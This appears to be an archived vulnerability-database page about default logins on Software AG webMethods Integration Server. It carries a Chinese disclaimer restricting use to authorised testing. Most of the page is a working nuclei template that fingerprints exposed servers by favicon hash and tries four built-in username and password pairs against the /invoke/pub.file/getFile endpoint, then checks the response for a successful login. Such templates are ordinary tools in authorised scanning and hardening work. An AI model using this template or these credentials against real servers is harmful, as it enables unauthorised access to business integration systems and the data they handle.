---
title: 'webmethod-integration-default-login: WebMethod Integration Server Default Login'
cve: ''
severity: 高危
type: ''
vendor: softwareag
product: WebMethod Integration Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/webmethod/webmethod-integration-default-login.yaml
biupoc_url: https://poc.biu.life/ti/xZJbyXWZmoLeVaj2wHO3uZCF4a5w4rc5ov9cEbzPtp1mKXolC68FAfKEbBVIVVqzIKEryltOHXKpYwsskcQochEdJr4FsKAJOIXAsxNmjTC2YvBzZb4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/webmethod/webmethod-integration-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/webmethod/webmethod-integration-default-login.yaml
- https://www.ibm.com/docs/en/webmethods-integration/wm-my-webmethods-server/10.11.0?topic=server-logging-into-my-webmethods
- https://community.ibm.com/community/user/discussion/default-username-password-for-is-mws
- https://community.ibm.com/community/user/discussion/webmethods-1011-mws-default-username-and-password-unable-to-login
- https://www.ibm.com/support/pages/webmethods-knowlegebase-default-users-available-integration-servers-1800768
- https://www.ibm.com/support/pages/webmethods-knowlegebase-how-reverting-back-default-password-mws-and-1806628
---

# webmethod-integration-default-login: WebMethod Integration Server Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xZJbyXWZmoLeVaj2wHO3uZCF4a5w4rc5ov9cEbzPtp1mKXolC68FAfKEbBVIVVqzIKEryltOHXKpYwsskcQochEdJr4FsKAJOIXAsxNmjTC2YvBzZb4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WebMethod Integration Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: webmethod-integration-default-login

info:
  name: WebMethod Integration Server Default Login
  author: ChristianPoeschl,OleWagner,usdAG
  severity: high
  reference:
    - https://documentation.softwareag.com/
  classification:
    cpe: cpe:2.3:a:softwareag:webmethods:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 5
    shodan-query: "http.favicon.hash:-234335289"
    product: webmethods
    vendor: softwareag
  tags: default-login,webmethod,vuln
flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/invoke/pub.file/getFile"

    matchers:
      - type: dsl
        dsl:
          - status_code == 403 || status_code == 401
          - contains(to_lower(header), 'integration server')
        condition: and
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/invoke/pub.file/getFile"
    headers:
      Authorization: "{{base64(username + ':' + password)}}"
      Cookie: ssnid=

    cookie-reuse: false
    threads: 10
    attack: pitchfork
    payloads:
      username:
        - Administrator
        - Developer
        - Replicator
        - SAPUser
      password:
        - manage
        - isdev
        - iscopy
        - 22101999

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - com.wm.app.b2b.server
          - No filename supplied
        condition: and

      - type: word
        words:
          - com.wm.app.b2b.server.AccessException
          - Invalid credentials
        negative: true
        condition: and
# digest: 4a0a0047304502203ab41bc9416a03fe26c84c2bb3cd38f42044bc7ee11b86d8d9001fd0cbef4b2b022100d02896dda64601687f8e802a2fda4f74ee4e8993103d7f47bd1c0034e81bf58b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webmethod-integration-default-login-webmethod-integration-server-default-login.yaml`](../../pocs/2025/2025_webmethod-integration-default-login-webmethod-integration-server-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/webmethod/webmethod-integration-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/webmethod/webmethod-integration-default-login.yaml
- https://www.ibm.com/docs/en/webmethods-integration/wm-my-webmethods-server/10.11.0?topic=server-logging-into-my-webmethods
- https://community.ibm.com/community/user/discussion/default-username-password-for-is-mws
- https://community.ibm.com/community/user/discussion/webmethods-1011-mws-default-username-and-password-unable-to-login
- https://www.ibm.com/support/pages/webmethods-knowlegebase-default-users-available-integration-servers-1800768
- https://www.ibm.com/support/pages/webmethods-knowlegebase-how-reverting-back-default-password-mws-and-1806628
